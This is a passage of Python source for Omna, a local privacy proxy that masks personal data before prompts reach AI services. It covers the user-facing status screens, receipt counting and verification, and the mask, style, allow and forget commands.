        from . import pdf as _pdf

        both = h.get("ocr") and _pdf.available()
        print("files:        text, code, Word, Excel, RTF, ODT masked; pictures and PDFs: "
              + ("values blacked out" if both else "go as they are (needs macOS)")
              + "; the receipt says which")
    from . import ruleset as ruleset_file

    for line in ruleset_file.status_lines():
        print(line)
    cc = claude_code.status(claude_code.settings_file("user"))
    wired = cc["wired"]
    print(f"claude code:  {'wired' if wired else 'not wired'} ({cc['file']}){'  hook ok' if cc['hook'] else ''}{'' if wired else '  → `omna init`'}")
    skipping = claude_code.unprotected_sessions(port=a.port) if h and wired and not pause.masking_off() else []
    if skipping:
        n, (flag, who) = len(skipping), _skipping_words(skipping)
        print(f"claude code:  ⚠ {n} open session{' is' if n == 1 else 's are'} NOT masked: {who} "
              f"{'was' if n == 1 else 'were'} started with {flag}, which skips the settings that send Claude Code "
              f"through Omna  → {_skipping_fix(n, a.port, ', ')}")
    if h:
        last = h.get("extension_last_seen")
        if last and (time.time() - last) < 120:
            print(f"extension:    connected (v{h.get('extension_version') or '?'})")
        else:
            print("extension:    not connected yet  → already have the Omna Chrome extension? it connects within a minute (quit and reopen Chrome once after installing Omna); don't have it? chromewebstore.google.com/detail/omna/nnkjconloimokalfdghmhifcangdbmnc")
    if shutil.which("aider"):
        ast = aider.status()
        aw = ast["openai_base"] == f"{config.base_url(a.port)}/v1" or ast["anthropic_base"] == config.base_url(a.port)
        print(f"aider:        {'wired' if aw else 'not wired'}{'' if aw else '  → `omna enable aider`'}")
    if shutil.which("codex"):
        # Read the way Codex reads it (finding 8): our address at the top
        # level AND Codex on the built-in openai provider — not just "our
        # line is somewhere in the file".
        xst = codex.status(codex.settings_file())
        xw = xst["routed"] and xst["base_url"] == f"{config.base_url(a.port)}/v1"
        if xw:
            print("codex cli:    wired")
        elif xst["routed"]:
            print(f"codex cli:    NOT through omna — Codex points at {xst['base_url']}  → `omna enable codex`")
        elif xst["base_url"] and xst["provider"] != codex.BUILTIN_PROVIDER:
            print(f"codex cli:    NOT through omna — {xst['problem']}")
        else:
            print(f"codex cli:    not wired ({xst['problem']})  → `omna enable codex`")
    if continue_dev.detected():
        cst = continue_dev.status()
        print(f"continue:     {'wired' if cst['wired'] else 'not wired'}{'' if cst['wired'] else '  → `omna enable continue`'}")
    pol = Policy.load()
    if pol.org or pol.dept:
        print(f"enrolled:     {pol.org or '(no org)'} / {pol.dept or '(no department)'}  (device {pol.device_id})")
    ok, n, msg = receipts.verify()
    off_note = "  (OFF — nothing new is being logged)" if not pol.reports_enabled else ""
    total, bad = receipts.bad_receipts()
    print(f"receipts:     {total} total, {msg if ok else f'{len(bad)} don' + chr(39) + f't check out (first at {bad[0][0]}: {msg})'}; today: {_fmt_counts(_today_counts())}{off_note}"
          + (f"; ⚠ {receipts.missed().get('n', 0)} could not be written" if receipts.missed() else ""))
    print(_style_line(pol))
    print(tool_calls_line(pol))
    reg = extension_auth.registered()
    print(f"chrome link:  {'registered for ' + str(len(reg)) + ' browser(s) — the Omna Chrome extension proves who it talks to' if reg else 'not registered → `omna init` (then quit and reopen Chrome once)'}")
    print(_registry_line())
    recs_today = _today_receipts()
    print(_doors_line(h))
    print(_apps_today_line(pol, recs_today))
    print(_refused_line(recs_today))
    print("what leaves this machine: the masked request, to the AI provider you were already using. Your content never reaches Omna.")
    return 0



# ---------------------------------------------------------------- omna status (#41)
# Owner 2026-11-22: "it should be easy to read, very user-friendly ... look
# like Apple, not Windows." One headline, one line per thing that is covered,
# today in plain words, the proof, and a fix next to anything that is off.
# Everything technical stays in `omna status --details`.

def _mac_apps_route() -> tuple[str, bool] | None:
    """(the network service carrying this Mac's internet, does it send AI
    traffic through Omna?) — None when that cannot be read (not a Mac)."""
    if sys.platform != "darwin":
        return None
    from .mac import netproxy

    try:
        dev = ""
        r = subprocess.run(["route", "-n", "get", "default"], capture_output=True, text=True, timeout=5)
        for line in r.stdout.splitlines():
            if line.strip().startswith("interface:"):
                dev = line.split(":", 1)[1].strip()
        order = subprocess.run(["networksetup", "-listnetworkserviceorder"], capture_output=True, text=True, timeout=5).stdout
    except (OSError, subprocess.SubprocessError):
        return None
    service = ""
    last = ""
    for line in order.splitlines():
        line = line.strip()
        if line.startswith("(") and ")" in line and "Hardware Port" not in line:
            last = line.split(")", 1)[1].strip().lstrip("*").strip()
        elif "Hardware Port" in line and dev and f"Device: {dev})" in line:
            service = last
    if not service:
        return None
    try:
        url, enabled = netproxy.current_pac(service)
    except (OSError, subprocess.SubprocessError):
        return None
    return service, bool(enabled and "/omna/proxy.pac" in url)


def _when(ts: str) -> str:
    from datetime import datetime

    try:
        d = datetime.strptime(str(ts), "%Y-%m-%dT%H:%M:%S%z")
    except ValueError:
        return str(ts)[:16]
    return d.strftime("%b %-d, %-I:%M %p")


def _n(x: int) -> str:
    return f"{x:,}"


def _menu_bar_running() -> bool:
    """Is the Omna menu-bar icon running (it ends a Pause by itself)?"""
    r = subprocess.run(["pgrep", "-f", r"/bin/omna menubar$|Contents/MacOS/omna-menubar$"],
                       capture_output=True, text=True)
    return bool(r.stdout.strip())


def _system_door_on() -> None:
    """`omna init` sets up Mac-wide masking, so it also opens that door if it
    was switched off in Omna's settings (#41: status told a client "To fix:
    omna init" and nothing in init turned it back on)."""
    pol = Policy.load()
    if not pol.doors.get("system", True):
        pol.doors["system"] = True
        pol.save()


def _private_details_today(todays: list[dict]) -> int:
    """Every copy the person sent (#41, open item 50) — the same count as the dashboard and the
    daily count: receipts.details_once."""
    # The same count as the menu bar and the exported report (issue 10): report.plain.
    from . import report
    return report.plain(todays, (True, 0))["fields_masked"]


def today_counts() -> tuple[int, int, int]:
    """(messages to AI, blocked by an app that refuses Omna, private details
    hidden) today, from the receipts of every door. `omna status` and the
    menu bar (#44) both show these, so they always agree."""
    from datetime import date

    today = date.today().isoformat()
    todays = [r for r in receipts.tail(0, since=date.today()) if str(r.get("ts", "")).startswith(today) and r.get("door") != "control"]
    refused = sum(1 for r in todays if r.get("note") == "tls-refused")
    seen: set[str] = set()
    msgs = sum(1 for r in todays if _is_message(r) and receipts.new_message(r, seen)) + _chrome_sends_not_seen(todays)
    return msgs, refused, _private_details_today(todays)


CHROME_SEND_WINDOW_S = 20
# A file is attached, then the person types: its send can come minutes later.
CHROME_FILE_TO_SEND_S = 900


def _chrome_sends_not_seen(todays: list[dict]) -> int:
    return len(chrome_messages(todays))


def chrome_messages(todays: list[dict]) -> list[dict]:
    """The Omna for Chrome records that each are one message: a "sent" the
    door did not see, and a file sent with no "sent" record of its own (owner
    item 58). Its Hide, file and Send as-is records around a send are part of
    that send (one message used to count 2 to 3 times). `omna status`,
    the menu bar and the report all count with this."""
    from datetime import datetime

    def at(r):
        try:
            return datetime.strptime(str(r.get("ts")), "%Y-%m-%dT%H:%M:%S%z").timestamp()
        except ValueError:
            return None

    sent: dict[str, list[float]] = {}
    for r in todays:
        if r.get("door") == "chrome" and r.get("kind") == "sent" and (t := at(r)) is not None:
            sent.setdefault(str(r.get("host") or ""), []).append(t)
    for v in sent.values():
        v.sort()
    lone = []
    for r in todays:
        if r.get("door") != "chrome" or r.get("kind") not in ("file", "picture", "not_read"):
            continue
        t, times = at(r), sent.get(str(r.get("host") or ""), [])
        i = bisect.bisect_left(times, (t or 0) - 2)
        if t is not None and (i == len(times) or times[i] > t + CHROME_FILE_TO_SEND_S):
            lone.append(r)
    return chrome_sends_not_seen(todays) + lone


def chrome_sends_not_seen(todays: list[dict]) -> list[dict]:
    """Issue 18: messages sent with Omna for Chrome that never reached this
    computer's door — a Pause (issue 17: Chrome goes straight to the AI),
    Chrome not routed on this network, the door off. Each "sent" record counts
    unless a message from a web browser reached the door within
    CHROME_SEND_WINDOW_S seconds of it (then that receipt already counted it)."""
    from datetime import datetime

    from .system_door import _is_browser

    def at(r):
        try:
            return datetime.strptime(str(r.get("ts")), "%Y-%m-%dT%H:%M:%S%z").timestamp()
        except ValueError:
            return None

    # A receipt is written when the reply ENDS (a long streamed answer: 30 s
    # and more after the send — reviewer 2026-12-06), so the send time is the
    # receipt's time minus how long it took.
    from . import sites

    def site(r):
        s = sites._site(str(r.get("host") or r.get("upstream") or ""))
        return s.name if s is not None else str(r.get("host") or "")

    # Per site (2026-12-09, item 58): a Gemini message at the door must not
    # swallow a ChatGPT send made in the same seconds.
    seen: dict[str, list[float]] = {}
    for r in todays:
        if (r.get("door") in ("system", "deep") and _is_browser(r.get("app"))
                and _is_message(r) and (t := at(r)) is not None):
            seen.setdefault(site(r), []).append(t - (r.get("ms") or 0) / 1000)
    for v in seen.values():
        v.sort()
    out = []
    for r in todays:
        if r.get("door") != "chrome" or r.get("kind") != "sent":
            continue
        t = at(r)
        if t is None:
            continue
        times = seen.get(site(r), [])
        i = bisect.bisect_left(times, t - 2)
        if i == len(times) or times[i] > t + CHROME_SEND_WINDOW_S:
            out.append(r)
    return out


# Background requests apps send on their own — never a message (#53).
_BACKGROUND = re.compile(r"^/v1/code/|^/v1/messages/count_tokens|^/api/hatch/vm/wake")


def _is_message(r: dict) -> bool:
    """A receipt for something the person sent to an AI (#53, owner
    2026-11-23: the count climbed "every second when I have not given any
    input"). Not: the sites' own checks, reports and page loads Omna passes
    through, empty requests, and the background pings listed above."""
    if r.get("door") == "chrome":
        # Omna for Chrome writes a record per Hide click, not per send; the
        # send itself is the door's receipt. Its private details still count
        # (bug list row 5, 2026-11-25: one message showed as 2).
        # Known limit (reviewer 2026-11-25, not fixed): when Chrome's traffic does
        # not pass the Mac-wide door (door off, or "Not connected" on this
        # network), Chrome sends count 0 messages; private details still count.
        return False
    note = str(r.get("note") or "")
    # A WebSocket receipt (101) always records 0 bytes (both doors): it is a chat.
    empty = r.get("bytes_in", 1) == 0 and r.get("status") != 101
    if note == "tls-refused" or note.startswith("passthrough-") or empty or r.get("side"):
        return False
    route = str(r.get("route", "")).split("?", 1)[0]
    host = str(r.get("upstream") or r.get("host") or "")
    from . import sites
    # A site whose send address is known: only a send there is a message, not
    # its own calls (claude.ai ListRecents, Gemini batchexecute).
    s = sites._site(host) if route else None        # an old record with no address: counted as before
    # Not for the API door (Codex signed in with ChatGPT goes to chatgpt.com) or a
    # WebSocket (one receipt when it closes, route "websocket"): those are sends.
    # A route of exactly 80 characters was cut by an older door, its end lost
    # (a claude.ai send with real ids): counted as before.
    if sites.on(host, "chatgpt.com") and route.endswith("/codex/responses"):
        return True             # Codex signed in with ChatGPT, through the Mac-wide door
    if (s is not None and not s.api and s.sends and r.get("door") != "api" and r.get("status") != 101
            and len(route) != 80):
        return sites.sends(host, route) or sites.form_field(host, route) is not None
    # The Claude app's own calls on the API host (/api/…, privacy checks) are
    # not messages; the conversation goes to /v1/messages.
    if route and sites.on(host, "api.anthropic.com") and not re.match(
            r"/v1/(?:messages|complete|chat/completions|sessions/[^/]+/events)", route):
        return False
    return not _BACKGROUND.search(route)


def _skipping_words(sessions: list[dict]) -> tuple[str, str]:
    """Bug 4 (1.20), for both status screens: (the flag as it was typed,
    "process 4242" or "processes 1, 2, 3 and 4 more")."""
    values = {s["sources"] for s in sessions}
    flag = claude_code.SOURCES_FLAG
    if len(values) == 1:
        v = next(iter(values))
        if not v:
            flag += ' ""'
        elif set(v.split(",")) <= {"project", "local"}:
            flag += " " + v
    pids = [str(s["pid"]) for s in sessions]
    more = f" and {len(pids) - 3} more" if len(pids) > 3 else ""
    return flag, f"process{'' if len(pids) == 1 else 'es'} {', '.join(pids[:3])}{more}"


def _skipping_fix(n: int, port: int, join: str) -> str:
    return (f"restart {'it' if n == 1 else 'each'} as {claude_code.ENV_KEY}={config.base_url(port)} claude ..."
            f"{join}or add user to its {claude_code.SOURCES_FLAG} list")


def cmd_status(a) -> int:
    """The client screen (#41). Owner 2026-11-22: easy to read, "like Apple,
    not Windows". Wording from a fresh client read-through of the real screens:
    never claim protection that is not there, every fix true, fits 80 columns."""
    if getattr(a, "details", False):
        return _status_details(a)
    from .proxy import __version__

    h = _health(a.port)
    pol = Policy.load()
    IND = " " * 19
    rows: list[tuple[str, str, list[str]]] = []       # (mark, name, lines under it)

    def footer(out: list[str]) -> None:
        from . import updatecheck

        new = updatecheck.available()       # open item 55: a small saved file, never the internet
        if new:
            out += ["", f"  Update available: Omna {new}", f"  To update: {updatecheck.update_line()}"]
        out += ["", f"  Omna {__version__} · more detail: omna status --details"]

    if not h or pause.masking_off():
        st = pause.state()
        out: list[str] = []
        cc_st = claude_code.status(claude_code.settings_file("user"))
        cc_on = cc_st["wired"]
        at = lambda ts: time.strftime("%-I:%M %p", time.localtime(ts))   # noqa: E731
        if st and st.get("until") and (pause.minutes_left() or 0) > 0:
            out += [f"Omna is paused for {pause.minutes_left()} more minutes — nothing is masked",
                    "", "  What you type goes to AI exactly as you wrote it until then."]
            if cc_on and not h:
                out.append("  Claude Code will not work until it is back.")
            if h or _menu_bar_running():   # issue 17: the running service ends it too
                out.append(f"  It turns back on by itself at {at(st['until'])}.")
            else:
                out.append("  It will not turn back on by itself (Omna is not running).")
            out.append("  To turn it on now: omna start -d")
        elif pause.masking_off():
            # "Until resumed" (row 38): Omna keeps running and forwards as-is.
            out += ["Omna is paused until you resume it — nothing is masked", "",
                    "  What you type goes to AI exactly as you wrote it until then."]
            if cc_on and not h:
                out.append("  Claude Code will not work until it is back.")
            out.append("  To turn it on: Resume in the menu bar, or omna start -d")
        elif st and st.get("until"):
            out += [f"Omna's pause ended at {at(st['until'])}, but it did not turn back on", "",
                    "  (Omna is not running, so nothing turned it on).",
                    "  What you type goes to AI exactly as you wrote it.",
                    "  To turn it on: omna start -d"]
        else:
            out += ["Omna is OFF — nothing is masked", "",
                    "  What you type goes to AI exactly as you wrote it."]
            if cc_on:
                # `omna stop` blanks Claude Code's own settings, so a chat goes straight
                # to the AI: it works, unmasked. Only a Claude Code still pointing at Omna
                # cannot connect (reviewer F04).
                out.append("  Claude Code still works, but unmasked, until Omna is on."
                           if cc_st.get("paused")
                           else "  Claude Code will not work until it is on.")
            else:
                # Not connected to anything (never set up, or uninstalled): starting alone
                # would leave Claude Code unprotected, so name the step that connects it (F20).
                out.append(f"  Omna is not set up on {config.this_computer()} yet: omna init connects it.")
            out.append("  To turn it on: omna start -d")
        footer(out)
        print("\n".join(out))
        return 0

    cc = claude_code.status(claude_code.settings_file("user"))
    fixes: list[str] = []
    INIT = "omna init (asks for your Mac password)" if sys.platform == "darwin" else "omna init"
    rows.append(("✓", "Claude Code", []) if cc["wired"] else ("✗", "Claude Code", ["Not set up"]))
    if not cc["wired"]:
        fixes.append(INIT)
    # Bug 4 (1.20): a session started with `--setting-sources` and no `user`
    # skips the settings that send Claude Code through Omna (claude_code.py).
    called: dict[str, str] = {}                       # a row's name -> its name in the headline
    skipping = claude_code.unprotected_sessions(port=a.port) if cc["wired"] else []
    if skipping:
        n, (flag, who) = len(skipping), _skipping_words(skipping)
        row = f"{n} session{'' if n == 1 else 's'}"
        called[row] = f"{n} Claude Code session{'' if n == 1 else 's'}"
        under = [f"Started with {flag}, which skips",
                 "the settings that send Claude Code through Omna."]
        under += [f"What it sends is NOT masked ({who})."] if n == 1 else ["What they send is NOT masked", f"({who})."]
        rows.append(("✗", row, under))
        fixes.append(_skipping_fix(n, a.port, "\n" + IND))
    last = h.get("extension_last_seen")
    if last and (time.time() - last) < 120:
        rows.append(("✓", "Chrome", [f"Omna Chrome extension {h.get('extension_version') or ''}".rstrip()]))
    else:
        rows.append(("○", "Chrome", ["Not connected yet. Have the Omna Chrome extension? Quit",
                                     "and reopen Chrome once. Don't have it? Get it here:",
                                     "@chromewebstore.google.com/detail/omna/nnkjconloimokalfdghmhifcangdbmnc"]))
    if sys.platform == "darwin":
        doors = h.get("doors") or {}
        route = _mac_apps_route()
        if not doors.get("system"):
            rows.append(("✗", "Mac apps", ["Turned off — desktop AI apps go unmasked"]))
            fixes.append(INIT + ",\n" + IND + "then omna stop && omna start -d")
        elif route and not route[1]:
            rows.append(("✗", "Mac apps", [f"Not connected on {route[0]} — desktop AI apps",
                                           "(Claude, ChatGPT) go unmasked"]))
            fixes.append(INIT)
        else:
            rows.append(("✓", "Mac apps", ["Claude, ChatGPT and other AI apps"]))
    if shutil.which("aider"):
        ast = aider.status()
        aw = ast["openai_base"] == f"{config.base_url(a.port)}/v1" or ast["anthropic_base"] == config.base_url(a.port)
        rows.append(("✓", "Aider", []) if aw else ("✗", "Aider", ["Not set up"]))
        aw or fixes.append("omna enable aider")
    if shutil.which("codex"):
        xst = codex.status(codex.settings_file())
        xw = xst["routed"] and xst["base_url"] == f"{config.base_url(a.port)}/v1"
        rows.append(("✓", "Codex", []) if xw else ("✗", "Codex", ["Not set up"]))
        xw or fixes.append("omna enable codex")
    if continue_dev.detected():
        cw = continue_dev.status()["wired"]
        rows.append(("✓", "Continue", []) if cw else ("✗", "Continue", ["Not set up"]))
        cw or fixes.append("omna enable continue")

    off = [called.get(name, name) for mark, name, _ in rows if mark == "✗"]
    if not any(mark == "✓" for mark, _, _ in rows):
        out = ["Omna is running, but nothing is protected yet"]
    elif off:
        names = off[0] if len(off) == 1 else ", ".join(off[:-1]) + " and " + off[-1]
        verb = "are" if len(off) > 1 or off[0].endswith(("apps", "sessions")) else "is"
        out = [f"Omna is on — but {names} {verb} not protected"]
    else:
        out = ["Omna is on — protecting everything below"]
    out.append("")
    for mark, name, under in rows:
        first = under[0] if under else ""
        out.append(f"  {mark}  {name:<14}{first}".rstrip())
        for more in under[1:]:
            out.append("     " + more[1:] if more.startswith("@") else IND + more)
    # One fix line, each step once (read-through 2: "omna init" was said twice).
    longest = max(fixes, key=len) if fixes else None
    steps = [longest] if longest else []
    steps += [f for f in dict.fromkeys(fixes) if f != longest and not longest.startswith(f)]
    for i, f in enumerate(steps):
        out.append(("  To fix: " if i == 0 else "          ") + f)
    out.append("")

    # Bug 3 (1.20): the last line below is the INSTALLED version. After an
    # update it showed the new number while the old version was still masking.
    running_v = h.get("plugin")
    if _version_numbers(running_v) and _version_numbers(__version__) and running_v != __version__:
        out.append(f"  {'Update':<17}⚠ Omna {running_v} is still running — {__version__} is installed")
        out.append(f"{IND}To switch: omna stop, then omna start -d")
    msgs, refused, details = today_counts()
    line = f"{_n(msgs)} message{'' if msgs == 1 else 's'} to AI · {_n(details)} private detail{'' if details == 1 else 's'} hidden"
    out.append(f"  {'Today':<17}{line}")
    if refused:
        out.append(f"{IND}{_n(refused)} connection{'' if refused == 1 else 's'} closed by an app before sending (see --details)")
    total, bad = receipts.bad_receipts()
    gap = receipts.missed()
    if gap:
        n = int(gap.get("n", 0))
        out.append(f"  {'Proof':<17}⚠ {_n(n)} receipt{'' if n == 1 else 's'} could not be written "
                   f"(last: {_when(gap.get('last', ''))}). Masking still works.")
        out.append(f"{IND}Check that {config.receipts_path()} can be written to")
    if not total:
        if not gap:
            out.append(f"  {'Proof':<17}Nothing yet — a receipt is written for every message")
    elif not bad:
        if not gap:
            out.append(f"  {'Proof':<17}{_n(total)} receipt{'' if total == 1 else 's'} on {config.this_computer()}, none changed ✓")
    else:
        out.append(f"  {'Proof':<17}⚠ {_n(len(bad))} of {_n(total)} receipts don't check out")
        out.append(f"{IND}(first: {_when(bad[0][1])}). All others do. Masking still works.")
    if not pol.reports_enabled:
        out.append(f"{IND}Receipts are off — nothing new is written down")
    failed = h.get("smart_failed") or {}
    if h.get("smart") and not (h.get("smart_models") or []) and failed:
        out.append(f"  {'Smart masking':<17}⚠ Not working — names in sentences go unmasked.")
        out.append(f"{IND}To fix: omna stop && omna start -d")
    elif not h.get("smart"):
        out.append(f"  {'Smart masking':<17}Off — names in sentences are not caught")
        out.append(f"{IND}Turn on: omna smart on")
    if pol.privacy_filter == "on":
        out.append(f"  {'Privacy filter':<17}On — extra name checks")
    else:
        out.append(f"  {'Privacy filter':<17}Off (normal)")
        out.append(f"{IND}For extra name checks: omna privacy-filter on")
    from .engine import registry_status

    if registry_status().get("at_rest") not in ("encrypted", "empty"):
        out.append(f"  {'':<17}⚠ Your real values are NOT encrypted on {config.this_computer()}")
    out += ["", "  Only the masked message goes to the AI you already use.",
            "  Your content never reaches Omna."]
    footer(out)
    print("\n".join(out))
    return 0

_CONTROL_WORDS = {"protection-paused": "Omna was paused (nothing masked until it is back on)",
                  "protection-stopped": "Omna was stopped (nothing masked until it is started)",
                  "protection-resumed": "Omna was back on"}


def _log_date(text: str) -> date:
    """A ``--since``/``--until`` date (#195): YYYY-MM-DD and nothing else, so
    a typo is refused here with the shape to use, not a traceback later."""
    if not re.fullmatch(r"\d{4}-\d{2}-\d{2}", text):
        raise argparse.ArgumentTypeError(f"not a date: {text!r} (use YYYY-MM-DD, e.g. 2026-12-10)")
    try:
        return date.fromisoformat(text)
    except ValueError:
        raise argparse.ArgumentTypeError(f"not a real date: {text!r} (use YYYY-MM-DD, e.g. 2026-12-10)") from None


def cmd_log(a) -> int:
    since = getattr(a, "since", None)
    until = getattr(a, "until", None)
    if since is not None and until is not None and since > until:
        print(f"omna: --since {since.isoformat()} is after --until {until.isoformat()}; "
              "give the earlier date first", file=sys.stderr)
        return 2
    if a.verify:
        if a.json:
            # Every bad receipt, not just the first (#195): the same list
            # `omna status` uses, in a shape that can be pasted into a report.
            # The exit code matches the text form: 0 intact, 1 broken.
            total, bad = receipts.bad_receipts()
            print(json.dumps({"ok": not bad, "total": total,
                              "bad": [{"line": n, "ts": ts} for n, ts in bad]}))
            return 0 if not bad else 1
        ok, n, msg = receipts.verify()
        print(f"{'OK' if ok else 'BROKEN'}: {n} receipts, {msg}")
        return 0 if ok else 1
    # With a date window and no explicit -n, show the whole window: guessing
    # -n for one particular day is the problem the window exists to remove.
    # Without a window the default is still the last 20.
    n = a.n if a.n is not None else (0 if since is not None or until is not None else 20)
    rows = receipts.tail(n, since=since, until=until)
    if not rows:
        print("no receipts in that window" if since is not None or until is not None else "no receipts yet")
        return 0
    if a.json:
        for r in rows:
            print(json.dumps(r, sort_keys=True))
        return 0
    print(f"{'time':<20} {'route':<28} {'st':>3} {'ms':>6}  masked")
    for r in rows:
        ts = str(r.get("ts", ""))[:19].replace("T", " ")
        what = _fmt_counts(r.get('masked') or {})
        note = str(r.get("note") or "")
        if note.startswith("file-not-masked:"):     # something went out unread (#160, finding 7)
            said = "NOT masked: " + receipts.not_masked_words(note)
            what = said if what == "-" or not what else f"{what}  ·  {said}"
        elif note in _CONTROL_WORDS:
            what = _CONTROL_WORDS[note]
        elif note.startswith(("passthrough", "passthrough-nonprompt")):
            what = (what + "  ·  " if what and what != "-" else "") + "sent as it is (not a prompt Omna can read)"
        print(f"{ts:<20} {str(r.get('route',''))[:28]:<28} {r.get('status',''):>3} {r.get('ms',''):>6}  {what}")
    return 0


def _explain_mask(r, text: str) -> None:
    """`omna mask --explain`: every catch, and why a value was left alone (#190).

    Written to the error stream, like `--counts`, so the masked text on stdout
    can still be piped or pasted. The reasons are the four a person can act on:
    a Never hide entry of theirs that matches, a category they switched off, an
    entry the engine refused, or nothing in the text at all.
    """
    from . import ruleset as ruleset_file

    if r.catches:
        width = max(len(c["entity"]) for c in r.catches)
        print("caught:", file=sys.stderr)
        for c in r.catches:
            line = f"  {c['entity']:<{width}}  {c['layer']:<3}  {c['action']}"
            if c["validated"]:
                line += "  checksum-validated"
            print(line, file=sys.stderr)
    else:
        print("caught: nothing — no value in this text looked like a secret or a personal detail",
              file=sys.stderr)

    s = ruleset_file.summary()
    reasons: list[str] = []
    for pattern, shown in zip(s["never_patterns"], s["never"]):
        try:
            if re.search(pattern, text):
                reasons.append(f"{shown!r} is in your Never hide list (omna allow), so it is left as it is "
                               f"(a secret is still hidden, always)")
        except re.error:
            reasons.append(f"your Never hide entry {pattern!r} is not a valid pattern, so it is not applied")
    for kind in s["mask_off"]:
        reasons.append(f"{kind} is switched off (omna categories), so a value of that kind is not caught")
    for pattern in s["ignored_allowlist"]:
        reasons.append(f"your Never hide entry {pattern!r} was refused by the engine: it would hide everything, "
                       f"so it does nothing")
    if s["error"]:
        reasons.append(f"{config.ruleset_path()} {s['error']}, so none of its entries are applied")
    if reasons:
        print("left alone:", file=sys.stderr)
        for reason in reasons:
            print(f"  {reason}", file=sys.stderr)


def cmd_mask(a) -> int:
    # `a.text` is a list (nargs="*") so that `omna mask app NAME` (set an app's
    # policy action to "mask") and the original `omna mask TEXT [--smart] [--counts]`
    # (mask a piece of text) can share one subcommand name — see the report for why.
    args: list[str] = a.text
    if len(args) == 2 and args[0] == "app":
        name = args[1]
        pol = Policy.load()
        pol.set_app(name, "mask")
        _save_policy(pol, a)
        print(f'omna: {name!r} → mask (default: every request from this app is masked)')
        return 0

    from .engine import MaskingSession

    if not args:
        text = sys.stdin.read()
    elif len(args) == 1:
        text = sys.stdin.read() if args[0] == "-" else args[0]
    else:
        text = " ".join(args)
    from .style import REALISTIC, TOKENS

    if a.smart:
        # The smart models count as ready only in the process that loaded them
        # (the proxy does it at start). Without this, --smart silently ran the
        # rules alone every time (Muse QA 2026-11-19). Loading = hash-check the
        # files on disk, or download them on the first run.
        from . import smart as smart_models

        smart_models.download_models()
        if smart_models.mode(True) != "smart":
            print("omna: the smart models could not be loaded — this used fast masking only",
                  file=sys.stderr)
    s = MaskingSession(smart=a.smart)
    r = s.mask_text(text, style=REALISTIC if a.realistic else TOKENS)
    sys.stdout.write(r.masked)
    if not r.masked.endswith("\n"):
        sys.stdout.write("\n")
    if a.counts:
        print(f"masked: {_fmt_counts(r.counts)}", file=sys.stderr)
    if a.explain:
        _explain_mask(r, text)
    return 0


def cmd_style(a) -> int:
    """Show or change how a masked value is WRITTEN.

    Worth a command of its own because the two styles are a safety trade, not a
    preference. A numbered token that is ever left behind is visibly wrong and
    somebody notices. A realistic fake value that is left behind looks like
    ordinary data, nobody notices, and it gets committed to a repository.
    """
    import textwrap

    from .style import REALISTIC, TOKENS, style_for_door, style_for_extension

    def wrapped(text: str, indent: str = "      ") -> str:
        return textwrap.fill(text, 76, initial_indent=indent, subsequent_indent=indent)

    pol = Policy.load()
    doors = (("api", "coding tools (Claude Code, aider, Codex, Continue, VS Code)"),
             ("system", "your browser and the chat websites"),
             ("deep", "a named desktop app (deep capture)"))

    if not a.value:
        print(f"masking style: {pol.style}")
        for door, what in doors:
            d = style_for_door(door, pol.style)
            mark = "   <- refused here" if d.refused else ""
            print(f"  {door + ' door':<13} {what}\n  {'':<13} writes: {d.style}{mark}")
        # The Chrome extension masks inside the browser, before the plugin
        # sees the request at all, so it gets its own line — a person who has
        # both installed needs to know what the browser will actually write.
        ext = style_for_extension(pol.style, pol.doors.get("system", True))
        mark = "   <- refused here" if ext.refused else ""
        print(f"  {'browser ext':<13} the Omna extension, masking inside the browser"
              f"\n  {'':<13} writes: {ext.style}{mark}")
        refusal = style_for_door("api", pol.style)
        if refusal.refused:
            print("\nWhy:")
            print(wrapped(refusal.reason + ".", "  "))
        if ext.refused and ext.requested == REALISTIC:
            print("\nAnd in the browser extension:")
            print(wrapped(ext.reason + ".", "  "))
        print("\n  omna style tokens      a numbered token, everywhere (the default)")
        print("  omna style realistic   a realistic fake value instead — browser only")
        return 0

    pol.style = a.value
    _save_policy(pol, a)
    if a.value == TOKENS:
        print("omna: masking style is now numbered tokens, at every door.")
        print("      Values already masked keep whichever stand-in they were given,")
        print("      so replies about them still come back right.")
        return 0

    print("omna: masking style is now realistic fake values.")
    print("      Where: the system door only — your browser and the chat websites.")
    print("      An e-mail is sent as something like robert.jones@example.org")
    print("      instead of a numbered token, which reads better to the AI.")
    print("      NOT here:")
    print(wrapped(style_for_door("api", REALISTIC).reason + ".", "        "))
    ext = style_for_extension(REALISTIC, pol.doors.get("system", True))
    if ext.refused:
        print("      NOT in the Omna browser extension either, right now:")
        print(wrapped(ext.reason + ".", "        "))
    print("      Why: a leftover token is obviously wrong and someone notices;")
    print("      a leftover fake value looks like real data and gets committed.")
    print("      Secrets are never faked, under any style — a fake API key that")
    print("      looked real would be the worst thing Omna could hand you.")
    if not pol.restore_browser:
        print("\nomna: Restore on reply is OFF, so YOU will read the fake values")
        print("      too, and they will look real to you. Turn on \"Restore on reply\"")
        print("      in the menu bar (Settings) if that is not what you want.")
    return 0


def cmd_allow(a) -> int:
    from .engine import MaskingSession

    try:
        MaskingSession().allow(a.value)
    except ValueError as e:
        print(f"omna: {config.ruleset_path()} cannot be read ({e}); nothing changed. Fix or remove that file, then try again", file=sys.stderr)
        return 1
    print(f"omna: added {a.value!r} to Never hide — Omna leaves it visible from now on (ruleset {config.ruleset_path()}). "
          "It applies from the next message.")
    return 0


def cmd_mask_always(a) -> int:
    from .engine import MaskingSession

    if not re.fullmatch(r"[A-Z][A-Z_]*", a.label):
        print(f"omna: --label must be capital letters and _ only, like CLIENT or PROJECT_NAME (got {a.label!r})", file=sys.stderr)
        return 2
    value = a.value.strip()
    if len(value) < 2:
        print("omna: mask-always needs a value of at least 2 characters, e.g. omna mask-always \"Acme Corp\"", file=sys.stderr)
        return 2
    try:
        MaskingSession().mask_always(value, a.label)
    except ValueError as e:
        print(f"omna: {config.ruleset_path()} cannot be read ({e}); nothing changed. Fix or remove that file, then try again", file=sys.stderr)
        return 1
    print(f"omna: added {value!r} to Always mask — Omna hides it as [{a.label}_n], any capitalisation "
          f"(ruleset {config.ruleset_path()}). "
          "It applies from the next message.")
    return 0


def cmd_forget(a) -> int:
    from . import vault
    from .engine import MaskingSession

    MaskingSession().forget()
    print("omna: token registry wiped" + (", and its key removed from your Keychain" if vault._kc_supported() else "")
          + ". The running curl command forgets too, on its next request.")
    return 0


def _auto_wire_other_tools(port: int) -> None:
    """Wire aider and Codex CLI too, but only if they're actually installed —
    `omna init` shouldn't scatter config files for tools the person doesn't use.
    Never let one tool's failure (e.g. a read-only config file) stop `omna init`
    before it reaches the Mac system-proxy + certificate setup that follows."""
